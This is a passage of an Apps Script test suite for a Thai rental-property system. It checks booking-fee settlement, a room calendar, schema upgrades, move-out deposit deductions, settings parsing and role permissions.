  const riD = as('movein.draft.save', { record: { tenancyId: ttD, kind: 'RI', lines: [{ key: 'rent', label: 'ค่าเช่า', satang: 500000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: -499999 }] } });
  const rdD = as('movein.draft.save', { record: { tenancyId: ttD, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'other', label: 'ส่วนลด', satang: -10000 }, { key: 'booking_deduct', label: 'หักค่าจองห้องพัก', satang: -290000 }] } });
  const stD = as('booking.settle', { id: kD.id, refundSatang: 0, expectUpdatedAt: rowOf(kD.id).updatedAt });
  check('ตัดค่าจองคงเหลือก่อนเข้าพัก/ผู้ที่ไม่ใช่ผู้ดูแล → ปฏิเสธ', [stD.ok, ed('booking.settle', { id: kD.id, refundSatang: 0 }).ok], [false, false]);
  const cfD1 = conf(riD.data.receipt.id, { payDate: '2025-05-02' });
  check('ค่าจอง 10,000 / RI 5,000 (หักได้ 4,999.99) / RD 3,000: ยืนยัน RI ได้ (ยังมีร่าง RD รับต่อ)', [riD.ok, rdD.ok, cfD1.ok], [true, true, true]);
  const cfD2 = conf(rdD.data.receipt.id, { payDate: '2025-05-02' });
  check('ยืนยัน RD ยอด 0 ได้แม้ค่าจองยังเหลือ (หักเพิ่มไม่ได้แล้ว) · เงินประกันในสัญญา = ผลรวมบรรทัด deposit เท่านั้น (ไม่ลดจากส่วนลด)',
    [cfD2.ok, cfD2.data && cfD2.data.receipt.amountSatang, findRow_(SHEETS.TENANCIES, ttD).depositSatang], [true, 0, 300000]);
  check('การจองแสดงค่าจองคงเหลือ 2,100.01 บาท (10,000 − 4,999.99 − 2,900)', [as('booking.get', { id: kD.id }).data.booking.leftoverSatang, rowOf(kD.id).status], [210001, 'เข้าพักแล้ว']);
  check('ตัดค่าจองคงเหลือ: ต้องระบุคืน/ไม่คืน · คืนเกินคงเหลือไม่ได้ · ต้องมี expectUpdatedAt ที่ตรง',
    [as('booking.settle', { id: kD.id, expectUpdatedAt: rowOf(kD.id).updatedAt }).ok, as('booking.settle', { id: kD.id, refundSatang: 210002, refundDate: todayIso_(), refundChannel: 'เงินสด', expectUpdatedAt: rowOf(kD.id).updatedAt }).ok,
      as('booking.settle', { id: kD.id, refundSatang: 0, expectUpdatedAt: '1999-01-01' }).ok], [false, false, false]);
  const finBeforeD = readRows_(SHEETS.FINANCE).length;
  const stD2 = as('booking.settle', { id: kD.id, refundSatang: 110001, refundDate: todayIso_(), refundChannel: 'เงินสด', expectUpdatedAt: rowOf(kD.id).updatedAt });
  const bD = rowOf(kD.id), fD = findRow_(SHEETS.FINANCE, bD.forfeitFinanceId) || {};
  check('ตัดค่าจองคงเหลือ: คืน 1,100.01 · ยึด 1,000 ลงรายรับอื่น ๆ (วันที่ไทย = วันที่ตัด) · สถานะยังเข้าพักแล้ว · คงเหลือเป็น 0',
    [stD2.ok, bD.status, Number(bD.refundSatang), Number(bD.forfeitSatang), Number(bD.settleSatang), fD.kind, Number(fD.amount), fD.date === todayIso_() && bD.settledDate === fD.date, readRows_(SHEETS.FINANCE).length - finBeforeD, stD2.data.booking.leftoverSatang],
    [true, 'เข้าพักแล้ว', 110001, 100000, 210001, 'รายรับอื่น ๆ', 1000, true, 1, 0]);
  check('ตัดซ้ำไม่ได้ · แถวรายรับที่ยึดแก้/ลบจากหน้ารายรับไม่ได้ · ไม่มีเตือนรายรับคลาดเคลื่อน',
    [as('booking.settle', { id: kD.id, refundSatang: 0, expectUpdatedAt: rowOf(kD.id).updatedAt }).ok, as('finance.delete', { id: bD.forfeitFinanceId }).ok, billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE), rows0(), readRows_(SHEETS.BOOKINGS)).length], [false, false, 0]);
  const cxRiD = as('movein.cancel', { id: riD.data.receipt.id, reason: 'ทดสอบยกเลิกหลังตัดค่าจอง' }), cxRdD = as('movein.cancel', { id: rdD.data.receipt.id, reason: 'ทดสอบยกเลิกหลังตัดค่าจอง' });
  let capErr = ''; try { bookingCheckDeductCap_(findRow_(SHEETS.TENANCIES, ttD), [{ key: 'booking_deduct', satang: -1 }], 'none'); } catch (e) { capErr = e.message; }
  check('หลังตัดค่าจองคงเหลือ: ยกเลิก RI/RD ที่หักค่าจองไม่ได้ (ข้อความชัด) · เพดานหัก = ค่าจอง − ยอดที่ตัด (หักเพิ่มแม้ 1 สตางค์ก็เกิน) · คงเหลือ 0',
    [cxRiD.ok, cxRdD.ok, /ตัดค่าจองคงเหลือแล้ว — ยกเลิกใบที่หักค่าจองไม่ได้/.test(cxRiD.error || ''), findRow_(SHEETS.MOVEIN_RECEIPTS, riD.data.receipt.id).status, /เกินค่าจอง/.test(capErr), bookingLeftover_(rowOf(kD.id))],
    [false, false, true, 'ออกแล้ว', true, 0]);
  const cxNoSettle = as('movein.cancel', { id: findRow_(SHEETS.MOVEIN_RECEIPTS, cfU3.data.receipt.id).id, reason: 'ทดสอบยกเลิกใบที่ยังไม่ตัดค่าจอง' });
  check('การเข้าพักที่ยังไม่ได้ตัดค่าจองคงเหลือ: ยกเลิกใบที่หักค่าจองได้ตามเดิม', cxNoSettle.ok, true);
  const taxD = as('billReport.tax', { year: todayIso_().slice(0, 4) }), cashD = as('billReport.cash', { month: todayIso_().slice(0, 7) });
  check('รายงาน: ค่าจองที่ยึดตอนตัดคงเหลือนับครั้งเดียว (ภาษี: ค่าจองที่ยึด · เงินสด: รายรับ 1,000 + คืน 1,100.01 เป็นข้อมูลประกอบ)',
    [taxD.data.bookingForfeit.total, cashD.data.bookingRefunds.items.filter(x => x.satang === 110001).length, cashD.data.days.reduce((n, d) => n + d.items.filter(i => i.inSatang === 100000).length, 0)], [taxD.data.bookingForfeit.total, 1, 1]);
  check('ภาษี: ยอดค่าจองที่ยึดรวมมีส่วนของการตัดคงเหลือ 1,000 (เพิ่มจากก่อนหน้า 600) = 1,600', taxD.data.bookingForfeit.total, 160000);
  // ร่างค้างอยู่ → ตัดไม่ได้
  const kE = mkIss('212', tB, 50000), ttE = conv('212', kE.id).data.tenancy.id;
  as('movein.draft.save', { record: { tenancyId: ttE, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }] } });
  check('ยังมีร่าง RI/RD ที่ยังไม่ยืนยัน → ตัดค่าจองคงเหลือไม่ได้', [as('booking.settle', { id: kE.id, refundSatang: 0, expectUpdatedAt: rowOf(kE.id).updatedAt }).ok, /ร่าง/.test(as('booking.settle', { id: kE.id, refundSatang: 0, expectUpdatedAt: rowOf(kE.id).updatedAt }).error || '')], [false, true]);

  // ---- ผูก RB ก่อนเปลี่ยนสถานะการจอง ----
  const k8 = mkIss('511', tC, 70000);
  const o8 = updateRow_;
  updateRow_ = function (sh) { if (sh === SHEETS.BOOKINGS) throw new Error('boom'); return o8.apply(this, arguments); };
  let c8; try { c8 = conv('511', k8.id); } finally { updateRow_ = o8; }
  check('ผูกการจองพลาดตอนเปลี่ยนสถานะ: ใบ RB ผูกการเข้าพักแล้ว (ทำก่อน) · การจองยัง จอง · ผูกซ้ำสำเร็จ', [c8.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, k8.rb).tenancyId === c8.data.tenancy.id, rowOf(k8.id).status,
    as('tenancy.save', { record: { id: c8.data.tenancy.id, bookingId: k8.id } }).ok, rowOf(k8.id).status], [true, true, 'จอง', true, 'เข้าพักแล้ว']);

  // ---- ปฏิทิน ----
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE, SHEETS.TENANCIES].forEach(clearSheet_);
  const td = todayIso_(), addD = n => tenAddDays_(td, n);
  const ct = as('tenancy.save', { record: { room: '111', tenant: { name: 'ผู้เช่าปฏิทิน 111' }, moveInDate: addD(-100), contractStart: addD(-100), contractMonths: 4, contractEnd: addD(20) } }).data.tenancy.id;
  as('tenancy.save', { record: { room: '112', tenant: { name: 'ผู้เช่าปฏิทิน 112' }, moveInDate: addD(-200), contractStart: addD(-200), contractMonths: 24 } });
  const e112 = readRows_(SHEETS.TENANCIES).filter(t => t.room === '112')[0];
  as('tenancy.end', { id: e112.id, moveOutDate: addD(-10), reason: 'ย้ายออกทดสอบ' });
  const bkA = bk('114', { tenantId: tA, expectedMoveIn: addD(10), bookedAt: addD(-3) }), bkB = bk('115', { tenantId: tB, expectedMoveIn: td }), bkC = bk('211', { tenantId: tC, expectedMoveIn: addD(-5) }), bkD = bk('212', { tenantId: tA, expectedMoveIn: addD(3) });
  const cal = as('booking.calendar', { from: addD(-30), to: addD(30) });
  const segOf = room => cal.data.rooms.filter(r => r.room === room)[0].segments;
  check('ปฏิทิน: ครบทุกห้องในผัง · เรียงเลขห้อง · มีชั้น', [cal.ok, FLOORS.every(f => f.rooms.every(x => cal.data.rooms.some(c => c.room === x))), cal.data.rooms[0].room, cal.data.rooms[0].floor, cal.data.today], [true, true, '111', 1, td]);
  check('ห้องที่มีผู้เช่า = occupied ปลายเปิด + ending 30 วันสุดท้ายก่อนสัญญาสิ้นสุด · ชื่อเห็นเฉพาะผู้ดูแล', [segOf('111').map(s => s.type), segOf('111')[0].to, segOf('111')[0].label, segOf('111')[1].from, segOf('111')[1].to, segOf('111')[0].refId === ct],
    [['occupied', 'ending'], '', 'ผู้เช่าปฏิทิน 111', addD(20 - 29), addD(20), true]);
  check('ผู้เช่าที่ย้ายออก = occupied ช่วงปิด (เริ่ม–วันย้ายออก)', [segOf('112').map(s => [s.type, s.to === addD(-10)])], [[['occupied', true]]]);
  check('การจอง "จอง" = booked เริ่มวันเข้าพักคาดไว้ ปลายเปิด · refId = รหัสการจอง', [segOf('114').map(s => s.type + ':' + s.from + ':' + s.to), segOf('114')[0].refId === bkA.data.booking.id, true], [['booked:' + addD(10) + ':'], true, true]);
  check('ห้องว่างไม่มีช่วง · การจองที่ยกเลิก/เข้าพักแล้วไม่ขึ้น', [segOf('311').length, (() => { setSt(bkD.data.booking.id, 'ยกเลิก'); const c = as('booking.calendar', { from: addD(-30), to: addD(30) }); return c.data.rooms.filter(r => r.room === '212')[0].segments.length; })()], [0, 0]);
  const ec = ed('booking.calendar', { from: addD(-30), to: addD(30) });
  check('ผู้แก้ไขเห็นปฏิทิน แต่ไม่เห็นชื่อ · ผู้ดูอย่างเดียวเรียกไม่ได้', [ec.ok, ec.data.rooms.filter(r => r.room === '111')[0].segments.map(s => s.label), vw('booking.calendar', { from: td, to: td }).ok], [true, ['', ''], false]);
  const sm = cal.data.summary;
  check('สรุปวันนี้: เข้าพักวันนี้ (115) · ภายใน 7 วัน (212 อีก 3 วัน) · เลยวันเข้าพัก (211) · 114 อีก 10 วัน ไม่ขึ้น',
    [sm.today.map(x => x.room), sm.upcoming.map(x => x.room), sm.overdue.map(x => x.room), sm.today[0].name, ec.data.summary.today[0].name], [['115'], ['212'], ['211'], 'ผู้จองบี ทดสอบ', '']);
  check('ช่วงวันที่ผิด/เกิน 400 วัน → error · ใช้นอก Cloudflare ไม่ได้', [as('booking.calendar', { from: td, to: addD(-1) }).ok, as('booking.calendar', { from: addD(-500), to: td }).ok, as('booking.calendar', { from: 'x', to: td }).ok], [false, false, false]);

  // ---- อัปเกรดจาก 2c: ตารางใบแรกเข้าเดิมไม่มีคอลัมน์ bookingId (อยู่กลางตาราง) → ข้อมูลเดิมไม่เพี้ยน ใบเก่ายังใช้ได้ ----
  {
    clearSheet_(SHEETS.MOVEIN_RECEIPTS);
    const shM = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(SHEETS.MOVEIN_RECEIPTS);
    const colsM = SCHEMA[SHEETS.MOVEIN_RECEIPTS], oldCols = colsM.filter(c => c.key !== 'bookingId');
    shM.getRange(1, 1, shM.getMaxRows(), colsM.length).clearContent();
    shM.getRange(1, 1, 1, oldCols.length).setValues([oldCols.map(c => c.label)]);
    const vals = oldCols.map(c => c.key === 'id' ? 'MI-old2c' : c.key === 'kind' ? 'RI' : c.key === 'docNo' ? 'RI202501000001' : c.key === 'amountSatang' ? 350000 : c.key === 'status' ? 'ออกแล้ว' : c.key === 'room' ? '311' : c.key === 'payer' ? 'ผู้เช่าเก่า 2c' : '');
    shM.getRange(2, 1, 1, vals.length).setValues([vals]);
    check('จำลองรุ่น 2c: หัวตารางไม่มีคอลัมน์ bookingId', shM.getRange(1, 1, 1, shM.getLastColumn()).getValues()[0].indexOf(colsM.filter(c => c.key === 'bookingId')[0].label), -1);
    const oldRows = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.id === 'MI-old2c');
    check('อ่านใบแรกเข้าเก่าได้หลังเพิ่มคอลัมน์: ข้อมูลเดิมไม่เพี้ยน · bookingId ว่าง · หัวตารางครบรุ่นใหม่',
      [oldRows.length, oldRows[0].kind, oldRows[0].docNo, Number(oldRows[0].amountSatang), oldRows[0].status, oldRows[0].payer, String(oldRows[0].bookingId || ''), shM.getRange(1, 1, 1, colsM.length).getValues()[0].map(String).join('|') === colsM.map(c => c.label).join('|')],
      [1, 'RI', 'RI202501000001', 350000, 'ออกแล้ว', 'ผู้เช่าเก่า 2c', '', true]);
    check('ใบเก่า (ไม่มีการจอง) ยังใช้งานได้: movein.list เห็น · ใบ RI ไม่ถูกนับเป็น RB · booking.list ทำงาน',
      [as('movein.list', { room: '311' }).data.receipts.filter(r => r.id === 'MI-old2c').length, as('booking.list', {}).ok], [1, true]);
    clearSheet_(SHEETS.MOVEIN_RECEIPTS);
  }

  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);

  // ---- ล้าง ----
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.FINANCE, SHEETS.HORGA_RECEIPTS].forEach(clearSheet_);
  ['202504', '202505', '202506'].forEach(m => ['RB', 'RI', 'RD'].forEach(pf => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  ['bill_rb_horga_last', 'bill_booking_fee_default'].forEach(k => setSetting_(k, ''));
  setSetting_('bill_booking_channels', JSON.stringify(['จองโดยตรงกับที่พัก']));
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  horgaSeqReset_();
}
onCloudflare_ = _cfHost;

console.log('\n── 2e-1. ย้ายออก (ขั้น 1 เซิร์ฟเวอร์): ค่าตั้ง · สิทธิ์ · คิดเงิน · หักบิลจากเงินประกัน · ยืนยัน/ยกเลิก RO · รายรับ ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  const props = PropertiesService.getScriptProperties();
  const TODAY = todayIso_(), TM = TODAY.slice(0, 7), TMK = TM.replace('-', '');
  const wipe = () => [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.FINANCE, SHEETS.BILL_METERS, SHEETS.BILL_ROOMS, SHEETS.HORGA_RECEIPTS, SHEETS.ROOM_CONDITIONS].forEach(clearSheet_);
  wipe();
  ['RO', 'RD', 'RC'].forEach(pf => props.deleteProperty('BILL_' + pf + '_HW_' + TMK));
  ['bill_ro_horga_last', 'bill_moveout_items', 'room_asset_prices'].forEach(k => setSetting_(k, ''));
  horgaSeqReset_();

  // ---- โครงสร้าง ----
  check('MOVEIN_KINDS มี RO · MoveInReceipts มี meta · Tenancies มี roId · ชนิดจุดมิเตอร์มี ย้ายออก · ช่องทางรายรับมี หักเงินประกัน',
    [MOVEIN_KINDS.indexOf('RO') >= 0, SCHEMA.MoveInReceipts.some(c => c.key === 'meta'), SCHEMA.Tenancies.some(c => c.key === 'roId'), BILL_METER_TYPES.indexOf('ย้ายออก') >= 0,
      SCHEMA.Finance.filter(c => c.key === 'channel')[0].options.indexOf('หักเงินประกัน') >= 0, BILL_PAY_CHANNELS.indexOf('หักเงินประกัน') < 0], [true, true, true, true, true, true]);

  // ---- เส้นทาง/สิทธิ์ ----
  const acts = ['moveout.get', 'moveout.deduct', 'moveout.draft.save', 'moveout.confirm', 'moveout.cancel', 'moveout.refund'];
  check('คำสั่ง moveout.* ครบมีเส้นทาง · ทั้งหมด ADMIN เท่านั้น · คำสั่งเขียน = WRITE+MUTATING (get ไม่ใช่)',
    [acts.filter(a => typeof API_ROUTES[a] !== 'function').length, acts.every(a => ADMIN_ONLY_ACTIONS.test(a)), acts.map(a => WRITE_ACTIONS.test(a) && MUTATING_ACTIONS.test(a))],
    [0, true, [false, true, true, true, true, true]]);
  check('ผู้แก้ไข/ผู้ดูอย่างเดียวเรียก moveout.* ไม่ได้', acts.map(a => [ed(a, { tenancyId: 'x', id: 'x' }).ok, vw(a, { tenancyId: 'x', id: 'x' }).ok]).reduce((s, r) => s.concat(r), []).every(v => v === false), true);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('moveout.get', { tenancyId: 'x' }).ok, as('moveout.draft.save', { tenancyId: 'x' }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ค่าตั้ง ----
  const sv = (k, v) => as('billBuilding.save', { values: { [k]: v } });
  check('ค่าตั้ง bill_ro_horga_last: ผิดรูปแบบปฏิเสธ · ถูกรับ · ว่างรับ',
    [sv('bill_ro_horga_last', 'RD202504000007').ok, sv('bill_ro_horga_last', 'RO20250400007').ok, sv('bill_ro_horga_last', 'RO202513000001').ok, sv('bill_ro_horga_last', 'RO202504000003').ok, sv('bill_ro_horga_last', '').ok], [false, false, false, true, true]);
  check('ค่าเริ่มต้นรายการใบย้ายออก = ค่าทำความสะอาด + ค่าล้างแอร์ (0 บาท) · ราคาทรัพย์สินว่าง',
    [JSON.stringify(moveOutCleanItems_(DEFAULT_SETTINGS.filter(d => d.key === 'bill_moveout_items')[0].value, 'x')), JSON.stringify(moveOutAssetPrices_())], [JSON.stringify([{ label: 'ค่าทำความสะอาด', baht: 0 }, { label: 'ค่าล้างแอร์', baht: 0 }]), '{}']);
  check('bill_moveout_items: หนึ่งบรรทัดต่อรายการ "ชื่อ | บาท" → JSON · ซ้ำข้าม · ว่างราคา = 0',
    [sv('bill_moveout_items', 'ค่าทำความสะอาด | 500\nค่าล้างแอร์ | 1,200.50\nค่ากุญแจ\nค่าทำความสะอาด | 9').ok, JSON.stringify(moveOutPresetItems_())],
    [true, JSON.stringify([{ label: 'ค่าทำความสะอาด', baht: 500 }, { label: 'ค่าล้างแอร์', baht: 1200.5 }, { label: 'ค่ากุญแจ', baht: 0 }])]);
  check('bill_moveout_items: ราคาติดลบ/ตัวอักษร/ทศนิยม 3 ตำแหน่ง/มีราคาไม่มีชื่อ/JSON เสีย → ปฏิเสธ · JSON อาร์เรย์รับ',
    [sv('bill_moveout_items', 'a | -1').ok, sv('bill_moveout_items', 'a | abc').ok, sv('bill_moveout_items', 'a | 1.234').ok, sv('bill_moveout_items', ' | 5').ok, sv('bill_moveout_items', '[{').ok, sv('bill_moveout_items', JSON.stringify([{ label: 'x', baht: 7 }])).ok, JSON.stringify(moveOutPresetItems_())],
    [false, false, false, false, false, true, JSON.stringify([{ label: 'x', baht: 7 }])]);
  check('room_asset_prices: บรรทัด "ชื่อ | บาท" และ JSON อ็อบเจ็กต์ → { ชื่อ: บาท } · ผู้ดูแก้ไม่ได้ · อ่านผ่านหน้าตั้งค่า',
    [sv('room_asset_prices', 'แอร์ | 3000\nรีโมทแอร์ | 150').ok, JSON.stringify(moveOutAssetPrices_()), sv('room_asset_prices', JSON.stringify({ 'ตู้เย็น 2 ประตู': 2500 })).ok, JSON.stringify(moveOutAssetPrices_()),
      api('billBuilding.save', { _session: vwS, values: { room_asset_prices: 'x | 1' } }).ok, 'room_asset_prices' in billBuildingValues_(), sv('room_asset_prices', 'x | -5').ok],
    [true, JSON.stringify({ 'แอร์': 3000, 'รีโมทแอร์': 150 }), true, JSON.stringify({ 'ตู้เย็น 2 ประตู': 2500 }), false, true, false]);
  sv('room_asset_prices', JSON.stringify({ 'ตู้เย็น 2 ประตู': 2500, 'แอร์': 3000 }));
  sv('bill_moveout_items', 'ค่าทำความสะอาด | 500\nค่าล้างแอร์ | 800');

  // ---- สูตรเงิน (ฟังก์ชันล้วน) ----
  const M = (D, ded, amt, mode, f) => JSON.stringify(moveOutMoney_(D, ded, amt, mode, f));
  const R = (avail, from, extra, forfeit, refund) => JSON.stringify({ avail: avail, fromDeposit: from, extraDue: extra, forfeit: forfeit, refund: refund });
  check('คิดเงิน ปกติ: ยอด < เงินประกันคงเหลือ → หัก · คืนที่เหลือ', M(300000, 100000, 60000, 'normal'), R(200000, 60000, 0, 0, 140000));
  check('คิดเงิน ปกติ: ยอด > คงเหลือ → หักหมด · เรียกเก็บเพิ่ม · คืน 0', M(300000, 100000, 250000, 'normal'), R(200000, 200000, 50000, 0, 0));
  check('คิดเงิน ปกติ: ส่งยอดยึดมาก็ไม่ยึด', M(300000, 0, 50000, 'normal', 99999), R(300000, 50000, 0, 0, 250000));
  check('คิดเงิน หนี: ไม่ส่งยอดยึด = ยึดที่เหลือทั้งหมด', M(300000, 0, 30000, 'abscond'), R(300000, 30000, 0, 270000, 0));
  check('คิดเงิน หนี: ยึดบางส่วน · เกินที่เหลือถูกตัดเหลือเท่าที่เหลือ · ติดลบ = 0', [M(300000, 0, 30000, 'abscond', 50000), M(300000, 0, 30000, 'abscond', 9e8), M(300000, 0, 30000, 'abscond', -5)],
    [R(300000, 30000, 0, 50000, 220000), R(300000, 30000, 0, 270000, 0), R(300000, 30000, 0, 0, 270000)]);
  check('คิดเงิน: หักไปแล้วเกินเงินประกัน → คงเหลือ 0 ไม่ติดลบ · ไม่มีเงินประกัน → ยอดทั้งหมดเรียกเก็บเพิ่ม', [M(100000, 150000, 20000, 'normal'), M(0, 0, 20000, 'normal')], [R(0, 0, 20000, 0, 0), R(0, 0, 20000, 0, 0)]);

  // ---- ตัวช่วยสร้างข้อมูล ----
  const mkTn = (room, name, extra) => as('tenancy.save', { record: Object.assign({ room: room, tenant: { name: name, phone: '0812345678' }, moveInDate: '2026-10-01', contractStart: '2026-10-01', contractMonths: 12 }, extra || {}) }).data.tenancy.id;
  const mkRd = (tn, satang) => {
    const d = as('movein.draft.save', { record: { tenancyId: tn, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: satang }] } });
    return as('movein.confirm', { id: d.data.receipt.id, payDate: TODAY, channel: 'เงินสด', expectUpdatedAt: d.data.receipt.updatedAt });
  };
  let invSeq = 0;
  const mkInv = (tn, room, name, total, month) => { invSeq++; return insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-2e' + invSeq, month: month || '2026-11', room: room, tenant: name, tenancyId: tn, status: 'ออกแล้ว', docNo: 'INV2026110' + String(invSeq).padStart(5, '0'), issueDate: '2026-10-31', dueDate: '2026-11-10', lines: '[]', extras: '[]', subtotal: total, roundAdjust: 0, total: total, issuedBy: 'a', issuedAt: '2026-10-31T00:00:00.000Z', history: '[]', updatedAt: '2026-10-31T00:00:00.000Z' }); };
  const roOf = id => findRow_(SHEETS.MOVEIN_RECEIPTS, id);
  const metaOf = id => JSON.parse(roOf(id).meta);
  const draft = (tn, extra) => as('moveout.draft.save', Object.assign({ tenancyId: tn, mode: 'normal', moveOutDate: TODAY, lines: [] }, extra || {}));
  const finByNote = re => readRows_(SHEETS.FINANCE).filter(f => re.test(String(f.note || '')));

  // ================= A: ย้ายออกปกติ ห้อง 411 =================
  const nameA = 'ผู้เช่าเอ ย้ายออก';
  const tA = mkTn('411', nameA);
  check('RD เงินประกัน 3,000 บาทออกแล้ว', mkRd(tA, 300000).ok, true);
  const iA1 = mkInv(tA, '411', nameA, 150000);
  const gA = as('moveout.get', { tenancyId: tA });
  check('moveout.get: เงินประกัน 300000 ที่มา RD · หักไปแล้ว 0 · คงเหลือ 300000 · บิลค้าง 1 ใบ 150000 · ยังไม่มี RO · มีรายการตั้งไว้ + ราคาทรัพย์สิน',
    [gA.ok, gA.data.deposit.satang, gA.data.deposit.source, gA.data.deducted.total, gA.data.availSatang, gA.data.openInvoices.length, gA.data.openInvoices[0].remaining, gA.data.ro, gA.data.presets.length, gA.data.assetPrices['แอร์'], gA.data.contract.status, gA.data.tenancy.tenantName],
    [true, 300000, 'RD', 0, 300000, 1, 150000, null, 2, 3000, 'ยังไม่หมดสัญญา', nameA]);

  // หักบิลจากเงินประกัน
  const dd = (inv, sat, tn) => as('moveout.deduct', { tenancyId: tn || tA, invoiceId: inv, satang: sat });
  check('หักบิลเกินยอดค้าง/เกินเงินประกัน/0/ติดลบ/บิลไม่ใช่ของผู้เช่า → ปฏิเสธ · ไม่มี RC เกิด',
    [dd(iA1.id, 150001).ok, dd(iA1.id, 0).ok, dd(iA1.id, -5).ok, dd('BI-none', 100).ok, dd(iA1.id, 12.5).ok, readRows_(SHEETS.BILL_PAYMENTS).length], [false, false, false, false, false, 0]);
  const d1 = dd(iA1.id, 100000);
  const rc1 = d1.ok ? d1.data.payment : {};
  check('หักบิล 1,000 บาทจากเงินประกัน: ได้ RC ยืนยันแล้ว ช่องทาง หักเงินประกัน ตัดบิลที่เลือก · ไม่มีเครดิต',
    [d1.ok, rc1.status, /^RC\d{12}$/.test(rc1.docNo), rc1.channel, rc1.amount, rc1.allocations.length, rc1.allocations[0].invId, rc1.allocations[0].satang, rc1.creditAdded, rc1.payerTenancyId === tA, d1.data.availSatang],
    [true, 'ยืนยันแล้ว', true, 'หักเงินประกัน', 100000, 1, iA1.id, 100000, 0, true, 200000]);
  const fRc = findRow_(SHEETS.FINANCE, rc1.financeId);
  check('รายรับของ RC หักเงินประกัน: รายรับค่าเช่า 1000 บาท ช่องทาง หักเงินประกัน', [fRc.kind, fRc.flow, Number(fRc.amount), fRc.channel], ['รายรับค่าเช่า', 'รายรับ', 1000, 'หักเงินประกัน']);
  check('บิลเหลือค้าง 500 บาท · moveout.get นับหักแล้ว 100000 คงเหลือ 200000',
    [billPayOpenInvoices_('411', readRows_(SHEETS.BILL_INVOICES), readRows_(SHEETS.BILL_PAYMENTS), { name: nameA, tenancyId: tA })[0].remaining, as('moveout.get', { tenancyId: tA }).data.deducted.total, as('moveout.get', { tenancyId: tA }).data.availSatang], [50000, 100000, 200000]);
  check('หักเกินเงินประกันคงเหลือถูกปฏิเสธ (บิลใหม่ 4,000 บาท หัก 2,000.01)', (() => { const x = mkInv(tA, '411', nameA, 400000); return [dd(x.id, 200001).ok, /เกินเงินประกันคงเหลือ/.test(dd(x.id, 200001).error || '')]; })(), [false, true]);
  const rcCancel = as('billPay.cancel', { id: rc1.id, reason: 'ทดสอบ' });
  check('ยกเลิก RC หักเงินประกัน ด้วยการยกเลิกใบเสร็จปกติ → รายรับหาย · หักได้อีก', [rcCancel.ok, findRow_(SHEETS.FINANCE, rc1.financeId), as('moveout.get', { tenancyId: tA }).data.availSatang], [true, null, 300000]);
  const d1b = dd(iA1.id, 100000);
  check('หักใหม่อีกครั้ง ได้เลข RC ใหม่ (ต่อจากเดิม)', [d1b.ok, d1b.data.payment.docNo > rc1.docNo], [true, true]);

  // ร่าง RO
  const forged = draft(tA, { lines: [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }, { key: 'asset_1', label: 'ทรัพย์สินเสียหาย: แอร์', satang: 200000 }, { key: 'discount', label: 'ส่วนลด', satang: -190000 }, { key: 'elec', label: 'ปลอม', satang: 999999 }],
    forfeitSatang: 100000, refundSatang: 999999, fromDepositSatang: 1, amountSatang: 1, docNo: 'RO000' });
  const roA = forged.ok ? forged.data.receipt : {};
  const mA = roA.meta || {};
  check('ร่าง RO ปกติ: ยอด 60000 · ไม่มีเลขที่ · คิดฝั่งเซิร์ฟเวอร์ (บรรทัด elec ปลอม/ยอดคืน/ยึดจากหน้าจอถูกทิ้ง) · หักจากเงินประกัน 60000 คืน 140000 ยึด 0',
    [forged.ok, roA.kind, roA.status, roA.docNo, roA.amountSatang, roA.lines.map(l => l.key).join(','), mA.fromDepositSatang, mA.extraDueSatang, mA.forfeitSatang, mA.refundSatang, mA.depositSatang, mA.deductedSatang, mA.mode],
    [true, 'RO', 'รอชำระ', '', 60000, 'clean_0,asset_1,discount', 60000, 0, 0, 140000, 300000, 100000, 'normal']);
  const badLines = [
    [{ key: 'clean_0', label: 'x', satang: -5 }], [{ key: 'discount', label: 'x', satang: 5 }], [{ key: 'bogus', label: 'x', satang: 5 }], [{ key: 'custom', label: '', satang: 5 }],
    [{ key: 'custom', label: 'x', satang: 0 }], [{ key: 'custom', label: 'x', satang: 1.5 }], [{ key: 'discount', label: 'ส่วนลด', satang: -100 }]];
  check('ร่างที่ผิด (ยอดติดลบ/ส่วนลดบวก/รหัสแปลก/ไม่มีชื่อ/0/ทศนิยม/ส่วนลดเกินยอดรวม) → ปฏิเสธ', badLines.map(l => draft(tA, { lines: l }).ok), Array(7).fill(false));
  check('วันที่/ประเภทผิด → ปฏิเสธ (ก่อนวันเข้าพัก · ผิดรูป · ประเภทแปลก)', [draft(tA, { moveOutDate: '2026-09-30' }).ok, draft(tA, { moveOutDate: 'วันนี้' }).ok, draft(tA, { mode: 'x' }).ok], [false, false, false]);
  check('ร่างเดียวต่อการเข้าพัก: บันทึกซ้ำ = แก้ร่างเดิม (id เดิม) · ตารางมี RO 1 แถว',
